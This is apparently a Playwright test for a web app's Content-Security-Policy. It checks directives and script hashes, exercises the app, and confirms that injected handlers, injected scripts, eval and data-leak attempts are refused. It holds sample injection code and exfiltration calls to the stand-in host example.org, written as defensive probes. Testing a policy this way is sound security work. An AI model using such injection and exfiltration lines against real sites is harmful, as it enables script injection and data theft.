// node tests/csp-test.js – the app's Content-Security-Policy (security concept, measure M2). In dist/index.html only the
// app's own script may run (by its sha256, written by build.sh), nothing may be sent to or loaded from another address,
// and there are no forms. Then the app is used under the policy (board, library, training and live mode, storage and
// export, a video from the device with the court finder's worker) and must not hit it once; and code smuggled into
// the page is refused. Serves dist/ on http://localhost with a small Node server. Build first with ./build.sh.
// Ends with ALL CSP CHECKS PASSED, or exit 1.
const {chromium}=require('playwright'),introSeen=require('./intro-seen'),http=require('http'),fs=require('fs'),path=require('path'),crypto=require('crypto');
const ROOT=path.join(__dirname,'..'),DIST=path.join(ROOT,'dist');
const TYPES={'.html':'text/html; charset=utf-8','.js':'text/javascript; charset=utf-8','.webmanifest':'application/manifest+json',
 '.png':'image/png','.css':'text/css','.woff2':'font/woff2','.txt':'text/plain; charset=utf-8'};
let fails=0;const ok=(c,m)=>{console.log(c?'ok  ':'FAIL',m);if(!c)fails++};

// what the policy must say, directive by directive
const WANT={'default-src':["'none'"],'style-src':["'self'","'unsafe-inline'"],'img-src':["'self'",'data:','blob:'],
 'media-src':["'self'",'blob:'],'font-src':["'self'"],'connect-src':["'self'"],'worker-src':["'self'",'blob:'],
 'manifest-src':["'self'"],'form-action':["'none'"],'base-uri':["'none'"]};

function staticChecks(){
 const a=fs.readFileSync(path.join(DIST,'index.html'),'utf8'),c=fs.readFileSync(path.join(ROOT,'index.html'),'utf8');
 const m=a.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)">/);
 ok(!!m,'app: the page carries a Content-Security-Policy');
 if(!m)return;
 const first=a.search(/<style|<link rel="stylesheet"|<script/);
 ok(a.indexOf(m[0])<first,'app: the policy comes before any style sheet or script');
 const dir={};for(const d of m[1].split(';').map(s=>s.trim()).filter(Boolean)){const [k,...v]=d.split(/\s+/);dir[k]=v}
 const scripts=[...a.matchAll(/<script>([\s\S]*?)<\/script>/g)];
 ok(scripts.length===2&&!/<script[^>]+src=/.test(a),'app: two scripts, the lines before the first paint and the program, written into the page ('+scripts.length+')');
 const hash=scripts.map(s=>"'sha256-"+crypto.createHash('sha256').update(s[1],'utf8').digest('base64')+"'");
 ok(JSON.stringify(dir['script-src'])===JSON.stringify(hash),'app: script-src is only the checksums of these two '+JSON.stringify(dir['script-src']));
 for(const [k,v] of Object.entries(WANT))ok(JSON.stringify(dir[k])===JSON.stringify(v),`app: ${k} ${v.join(' ')} `+JSON.stringify(dir[k]));
 const extra=Object.keys(dir).filter(k=>!(k in WANT)&&k!=='script-src');
 ok(!extra.length,'app: no other directives '+extra.join(' '));
 ok(!c.includes('Content-Security-Policy'),'claude: no policy of its own (Claude sets one around the artifact)');
}

function serve(dir){return new Promise(res=>{
 const s=http.createServer((q,r)=>{let u=decodeURIComponent(q.url.split('?')[0]);if(u.endsWith('/'))u+='index.html';
  const f=path.join(dir,path.normalize(u));if(!f.startsWith(dir)||!fs.existsSync(f)||fs.statSync(f).isDirectory()){r.writeHead(404);r.end();return}
  r.writeHead(200,{'Content-Type':TYPES[path.extname(f)]||'application/octet-stream','Cache-Control':'no-cache'});fs.createReadStream(f).pipe(r)});
 s.listen(0,()=>res({s,url:`http://localhost:${s.address().port}/`}))})}

// a short webm made in the browser (nothing from outside)
async function makeVideo(br){
 const p=await br.newPage();await p.goto('about:blank');
 const b64=await p.evaluate(async()=>{const c=document.createElement('canvas');c.width=640;c.height=360;const g=c.getContext('2d');
  const rec=new MediaRecorder(c.captureStream(25),{mimeType:'video/webm'}),parts=[];rec.ondataavailable=e=>parts.push(e.data);
  rec.start();const t0=performance.now();await new Promise(res=>{const f=()=>{const t=performance.now()-t0;g.fillStyle='#c9a26b';g.fillRect(0,0,640,360);g.strokeStyle='#fff';g.lineWidth=4;g.strokeRect(80+t/50,60,480,240);
   if(t<1200)requestAnimationFrame(f);else res()};f()});rec.stop();await new Promise(r=>rec.onstop=r);
  const buf=await new Blob(parts,{type:'video/webm'}).arrayBuffer();let s='';const u=new Uint8Array(buf);for(let i=0;i<u.length;i++)s+=String.fromCharCode(u[i]);return btoa(s)});
 await p.close();return Buffer.from(b64,'base64');
}

(async()=>{
 staticChecks();
 const {s,url}=await serve(DIST),br=require('./uebungen').brett(introSeen(await chromium.launch())),video=await makeVideo(br);
 const ctx=await br.newContext({viewport:{width:1366,height:860},acceptDownloads:true});
 // every refusal of the policy, as the page reports it
 await ctx.addInitScript(()=>{window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.effectiveDirective+' '+String(e.blockedURI||'').slice(0,60)),true)});
 const out=[];await ctx.route('**/*',r=>{const u=r.request().url();if(/^(http:\/\/localhost[:/]|data:|blob:)/.test(u))return r.continue();out.push(u);return r.abort()});
 const p=await ctx.newPage(),errs=[];p.on('pageerror',e=>errs.push(e.message));
 // closing a window or the settings takes its history entry back a moment later; only then may the address change, or that
 // step back would undo it
 const go=async h=>{await p.waitForFunction(()=>!(history.state&&history.state.cpLayer));await p.evaluate(h=>{location.hash=h},h);await p.waitForTimeout(400)};
 const csp=()=>p.evaluate(()=>window.__csp.splice(0));
 try{
  // 1. using the app hits the policy nowhere
  await p.goto(url+'#tafel');
  const sw=await p.evaluate(()=>Promise.race([new Promise(r=>setTimeout(()=>r(false),8000)),navigator.serviceWorker.ready.then(()=>true)]));
  ok(sw,'the service worker starts under the policy');
  await p.click('#f-play');await p.waitForTimeout(1500);
  await p.click('#hud-open');await p.waitForTimeout(300);await p.keyboard.press('Escape');
  await p.evaluate(L=>L.forEach(o=>put('items',o)),require('./uebungen')());await go('bibliothek');await p.click('#lib-grid .card');await p.waitForTimeout(500);await p.click('#m-board');await p.waitForTimeout(500);
  await go('training');await p.evaluate(()=>fromTemplate());await p.waitForTimeout(400);
  await p.evaluate(()=>startLive());await p.waitForTimeout(300);await p.click('#l-toggle');await p.waitForTimeout(800);await p.click('#l-close');await p.waitForTimeout(400);
  await p.click('#status');await p.waitForTimeout(300);
  const [dl]=await Promise.all([p.waitForEvent('download',{timeout:5000}).catch(()=>null),p.click('#io-exp')]);
  ok(!!dl,'export still downloads a file');
  await p.keyboard.press('Escape');
  await go('video');await p.setInputFiles('#v-file',{name:'test.webm',mimeType:'video/webm',buffer:video});await p.waitForTimeout(1500);
  const v=await p.evaluate(()=>{const x=document.querySelector('#vvid');return {rs:x.readyState,w:x.videoWidth}});
  ok(v.rs>=1&&v.w===640,'a video from the device opens '+JSON.stringify(v));
  await p.evaluate(()=>{const b=document.querySelector('#v-detect');if(b&&!b.disabled)b.click()});await p.waitForTimeout(2500);
  ok(p.workers().length>0,'the court finder runs in its worker ('+p.workers().length+')');
  const thumbs=await p.evaluate(()=>[...document.querySelectorAll('#vthumbs img')].filter(i=>i.complete&&i.naturalWidth).length);
  ok(thumbs>0,'the timeline pictures show ('+thumbs+')');
  const hit=await csp();
  ok(!hit.length,'the app never hits the policy '+JSON.stringify(hit.slice(0,5)));
  ok(!errs.length,'no page errors '+errs.join(' | '));

  // 2. code smuggled into the page is refused
  await p.evaluate(()=>{document.body.insertAdjacentHTML('beforeend','<img src="data:," onerror="window.__inj=1">');
   const s=document.createElement('script');s.textContent='window.__inj2=1';document.body.append(s)});
  await p.waitForTimeout(300);
  const inj=await p.evaluate(()=>[window.__inj,window.__inj2]),r1=await csp();
  ok(inj[0]===undefined&&inj[1]===undefined,'an injected handler and an injected script do not run '+JSON.stringify(inj));
  ok(r1.some(x=>x.startsWith('script-src-attr'))&&r1.some(x=>x.startsWith('script-src-elem')),'… and the policy says so '+JSON.stringify(r1));
  // (from a timer, so it runs as the page's own code: Playwright's own evaluate may always use eval)
  await p.evaluate(()=>setTimeout(()=>{try{eval('1');window.__ev='eval ran'}catch(e){window.__ev=e.name}},0));await p.waitForTimeout(200);
  const ev=await p.evaluate(()=>window.__ev),r3=await csp();
  ok(ev==='EvalError'&&r3.some(x=>x.startsWith('script-src eval')),'text cannot be run as code ('+ev+') '+JSON.stringify(r3));
  await p.evaluate(async()=>{await fetch('https://example.org/leak?d=1').catch(()=>{});new Image().src='https://example.org/p.png';
   navigator.sendBeacon('https://example.org/b','x');
   const f=document.createElement('form');f.action='https://example.org/f';f.method='post';document.body.append(f);try{f.submit()}catch(e){}});
  await p.waitForTimeout(500);
  const r2=await csp();
  ok(['connect-src','img-src','form-action'].every(d=>r2.some(x=>x.startsWith(d))),'sending to another address is refused: fetch, beacon, picture, form '+JSON.stringify(r2));
  ok(p.url().startsWith(url),'the page stays where it is');
 }catch(e){ok(false,'run: '+e.message.split('\n')[0])}
 ok(!out.length,'no request leaves the device '+out.slice(0,3).join(' '));
 await br.close();s.close();
 console.log(fails?`${fails} CSP CHECKS FAILED`:'ALL CSP CHECKS PASSED');process.exit(fails?1:0);
})();
